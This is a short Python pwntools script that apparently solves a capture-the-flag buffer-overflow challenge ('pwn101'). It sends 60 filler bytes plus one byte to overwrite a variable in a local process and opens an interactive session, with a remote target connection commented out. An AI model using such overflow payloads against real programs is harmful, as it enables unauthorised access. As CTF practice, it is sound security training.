from pwn import *

p = process('./pwn101-1644307211706.pwn101')
#p = remote("10.112.180.121", 9001)


payload = b"a" * 60
payload += b'1'

p.sendline(payload)
p.interactive()
